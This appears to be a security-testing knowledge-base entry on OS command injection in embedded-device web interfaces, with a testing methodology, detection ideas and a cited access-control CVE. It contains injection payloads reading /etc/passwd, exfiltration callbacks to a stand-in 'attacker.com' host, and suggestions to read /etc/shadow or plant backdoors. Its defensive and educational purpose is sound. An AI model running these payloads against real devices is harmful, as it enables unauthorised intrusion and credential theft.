---
agent: webapp
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 57
single_source_claims: 12
uncited_claims: 45
confidence: low
from_proposal: 20261202-085623.json
---

# OS Command Injection via Web Interface Parameters

Web management interfaces for embedded devices, IoT systems, and specialized hardware often accept parameters for network diagnostics, configuration, or system operations that are passed directly to OS shell commands without proper sanitization. When shell metacharacters are not filtered, attackers can inject arbitrary commands that execute with the privileges of the web service (often root on embedded systems).

## When this applies

- Web management interfaces for embedded devices, IoT, and specialized hardware
- Network diagnostics features (ping, traceroute, DNS lookup)
- Server configuration parameters accepting hostnames, IPs, or file paths
- Backup/restore features with file path inputs
- System monitoring and testing endpoints
- Physical security systems (access control, cameras, door locks)
- Industrial control system (ICS) web interfaces

## Triage signals

- Parameters named `server`, `host`, `hostname`, `ip`, `address`, `target`, `path`, `file`, `command`
- Features labeled "Test", "Ping", "Trace", "Check", "Verify", "Diagnose"
- Configuration pages for network settings, DNS, SMTP, syslog
- Backup/restore functionality with custom paths
- System information pages with dynamic refresh or data collection
- Authentication-protected but high-privilege web interfaces

## Investigation path

1. **Identify parameter accepting system-related input** → Locate HTTP parameters that appear to invoke backend system operations *(via HTTP proxy, parameter enumeration, web interface exploration)* → Look for parameters accepting hostnames, IPs, paths, or commands [95f14636aef0df1f-webapp]
2. **Test basic shell metacharacter injection** → Inject common command separators after a valid value *(via HTTP request manipulation)* → Try payloads like `valid_value; whoami`, `valid_value | id`, `valid_value && cat /etc/passwd`, ``valid_value`ls``` [95f14636aef0df1f-webapp]
3. **Observe application response or behavior** → Check for command output in response body, headers, or error messages *(via HTTP response analysis)* → Look for signs of command execution: command output, different error patterns, timing differences [95f14636aef0df1f-webapp]
4. **Test out-of-band confirmation** → If no direct output, use DNS exfiltration or HTTP callbacks *(via payloads like `; curl http://attacker.com/$(whoami)`, `; nslookup $(id).attacker.com`)* → Confirm execution through external request logs
5. **Verify privilege level** → Check effective user running commands *(via `whoami`, `id`, examining process environment)* → Embedded device web services often run as root [95f14636aef0df1f-webapp]
6. **Test variety of shell metacharacters** → Different shells and command contexts filter different characters *(via systematic testing of `;`, `|`, `&`, `&&`, `||`, `$()`, `` ` ``, newlines, `>`, `<`)* → Find which separators work in target environment

## Common vulnerable patterns

- **Network diagnostic features**: Ping, traceroute, nslookup tools that accept user-supplied targets
- **Configuration validation**: "Test connection" buttons for SMTP, LDAP, database, syslog servers
- **Path-based operations**: Backup/restore, log viewing, file download with user-controlled paths
- **Dynamic system info**: Status pages that run commands to collect system state
- **Elevated privilege contexts**: Web interfaces on specialized hardware often run as root rather than restricted web user [95f14636aef0df1f-webapp]

## Proof of impact

- **Command execution confirmation**: Show output of commands like `whoami`, `id`, `uname -a` in application response or via out-of-band channel
- **Privilege level**: Document whether commands run as root/system or restricted user [95f14636aef0df1f-webapp]
- **System access**: Demonstrate reading sensitive files (`/etc/shadow`, `/etc/passwd`, configuration files with credentials)
- **Persistence potential**: Show ability to write files, modify configuration, or establish backdoors
- **Network position**: Clarify if vulnerability requires authenticated access and what privilege level

## Detection ideas

- Monitor web server logs for parameters containing shell metacharacters (`;`, `|`, `&`, `$`, `` ` ``)
- Alert on web requests to diagnostic/configuration endpoints containing command patterns (`whoami`, `id`, `cat`, `curl`, `wget`, `nc`)
- Detect unusual child processes spawned by web service: shells (bash, sh), network tools (curl, wget, nslookup), system commands
- Flag outbound network connections initiated by web service to unexpected destinations
- Monitor file system writes from web service user to sensitive directories

## Pitfalls

- Not all parameters that look like they invoke commands actually do—confirm with testing rather than assuming
- Some systems filter specific characters but miss others; test comprehensive list of shell metacharacters
- Output may not appear in response; have out-of-band channels ready (DNS, HTTP callbacks)
- Embedded devices may have limited shell environments (busybox) with different command availability
- Authentication may be required; confirm whether this is pre-auth or post-auth vulnerability [95f14636aef0df1f-webapp]
- Testing in production environments may disrupt operations; coordinate with program and use read-only commands
- Programs may require specific impact demonstration beyond simple `whoami`—show credential access or system compromise

## Related techniques

- SQL injection (different injection target, same validation failure root cause)
- Template injection (code execution via template engines)
- XXE (command execution via XML parser features)
- Path traversal combined with file write for RCE

## Takeaways

- On web interfaces for embedded devices or specialized hardware, parameters accepting server names, hostnames, or IPs are high-value targets for command injection testing—check if shell metacharacters like semicolons, pipes, or backticks are sanitized [95f14636aef0df1f-webapp]
- Physical security and access control systems often run web management interfaces with elevated privileges; command injection in these contexts may execute as root rather than a restricted web user [95f14636aef0df1f-webapp]
- When testing parameters that appear to invoke backend network operations (ping, nslookup, connection tests), try injecting command separators after a valid value to test for OS command execution [95f14636aef0df1f-webapp]
- Authentication-required vulnerabilities in specialized hardware web interfaces can still have high impact if the product is deployed in security-critical environments—document the privilege requirement clearly in reports [95f14636aef0df1f-webapp]
- For command injection testing, start with common separators (`;`, `|`, `&&`) but test full range of shell metacharacters since different shells and contexts filter differently
- Use out-of-band confirmation (DNS lookups to controlled domain, HTTP callbacks) when command output doesn't appear in response
- On embedded systems, check if web service runs as root by executing `id` or `whoami`—this significantly increases severity

## Real-world cases

- ASSA ABLOY Seawing SC-1000 WebConfig (CVE-2026-97180): Privileged attacker could inject OS commands via the 'server' parameter in HTTP requests to the WebConfig interface due to missing input sanitization. Shell metacharacters were not filtered and commands executed with root privileges on the access control system. Fixed in version 1.5.14. [95f14636aef0df1f-webapp]

## Open questions

- What specific endpoint in the WebConfig interface contained the vulnerable parameter?
- Which shell metacharacters were most effective for exploitation?
- Was the vulnerable functionality for DNS testing, ping checks, or another network operation?
- Are other ASSA ABLOY products using similar web configuration interfaces potentially vulnerable?

## Sources

- [95f14636aef0df1f-webapp](https://cert.pl/en/posts/2026/11/CVE-2026-97180/)